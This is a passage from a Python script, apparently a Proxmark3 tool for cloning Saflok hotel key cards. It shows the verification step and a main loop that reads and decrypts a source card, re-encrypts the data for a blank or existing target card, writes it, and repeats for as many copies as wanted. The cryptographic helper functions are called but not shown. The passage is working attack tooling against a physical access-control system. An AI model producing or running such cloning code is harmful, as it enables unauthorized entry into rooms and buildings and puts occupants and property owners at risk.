        print("\n✓ VERIFICATION SUCCESSFUL! Card data matches.")
        
        # Parse and display cloned card info
        blocks = {1: verify_block1, 2: verify_block2}
        parsed_output = saflok_parse(new_uid, blocks)
        
        if parsed_output:
            print("\n" + "=" * 70)
            print("Cloned Card Information:")
            print("=" * 70)
            print(parsed_output)
        
        return True
    else:
        print("\n✗ VERIFICATION FAILED! Decrypted data does not match.")
        return False


def main():
    """Main entry point."""
    print("=" * 70)
    print("Proxmark3 Saflok Card Cloning Tool (Iceman/RRG Edition)")
    print("Enhanced with FM11RF08S Support")
    print("=" * 70)
    print()
    print("This script will:")
    print("1. Read and decrypt a source Saflok card")
    print("2. Request a target card (blank or existing Saflok card)")
    print("3. Re-encrypt the data using the target card's UID")
    print("4. Write the encrypted data to the target card")
    print("5. Verify the cloned card")
    print()
    print("Requirements:")
    print("- Proxmark3 with Iceman/RRG firmware")
    print("- pm3 client at ~/proxmark3/pm3")
    print("- Source Saflok card")
    print("- Target card (blank MIFARE Classic 1K, FM11RF08S, or existing Saflok card)")
    print()
    print("Supported card types:")
    print("- Standard MIFARE Classic 1K")
    print("- FM11RF08S (with enhanced compatibility)")
    print("- Other MIFARE-compatible cards")
    print()
    
    # Parse command line arguments
    debug_mode = "--debug" in sys.argv
    if debug_mode:
        sys.argv.remove("--debug")
        print("Debug mode enabled - will show detailed command output")
    
    # Check for proxmark3 client path
    pm3_client = None  # Will use default ~/proxmark3/pm3
    
    # Allow user to specify custom client path (after removing --debug)
    if len(sys.argv) > 1:
        pm3_client = sys.argv[1]
        print(f"Using custom Proxmark3 client: {pm3_client}")
    else:
        default_path = os.path.expanduser("~/proxmark3/pm3")
        print(f"Using default Proxmark3 client: {default_path}")
    
    try:
        # Initialize Proxmark3 controller
        pm3 = Proxmark3Controller(pm3_client, debug=debug_mode)
        
        # Step 1: Read source card (only once)
        source_uid, source_decrypted = read_saflok_card(pm3)
        
        if not source_uid or not source_decrypted:
            print("\nFailed to read source card. Exiting.")
            sys.exit(1)
        
        # Clone loop - can clone to multiple cards
        cards_cloned = 0
        
        while True:
            # Ask user to confirm before proceeding (default to yes)
            print("\n" + "=" * 70)
            if cards_cloned == 0:
                response = input("Proceed with cloning to target card? (yes/no) [yes]: ").strip().lower()
            else:
                response = input(f"Clone to another card? ({cards_cloned} card(s) cloned so far) (yes/no) [yes]: ").strip().lower()
            
            # Default to yes if empty input
            if response == '' or response in ['yes', 'y']:
                # Step 2: Clone to new card
                success = clone_to_new_card(pm3, source_decrypted)
                
                if success:
                    cards_cloned += 1
                    print("\n" + "=" * 70)
                    print(f"✓ CLONING COMPLETED SUCCESSFULLY! (Card {cards_cloned})")
                    print("=" * 70)
                    print("\nThe target card has been programmed with the Saflok data.")
                    print("The card is now ready to use.")
                else:
                    print("\n" + "=" * 70)
                    print("✗ CLONING FAILED")
                    print("=" * 70)
                    print("\nThe cloning process encountered errors.")
                    print("You can try again with another card.")
            else:
                # User said no
                if cards_cloned > 0:
                    print(f"\n✓ Session complete! Successfully cloned {cards_cloned} card(s).")
                else:
                    print("\nCloning cancelled.")
                sys.exit(0)
            
    except KeyboardInterrupt:
        print("\n\nOperation cancelled by user.")
        sys.exit(1)
    except Exception as e:
        print(f"\n\nERROR: {e}")
        import traceback
        traceback.print_exc()
        sys.exit(1)


if __name__ == "__main__":
    main()
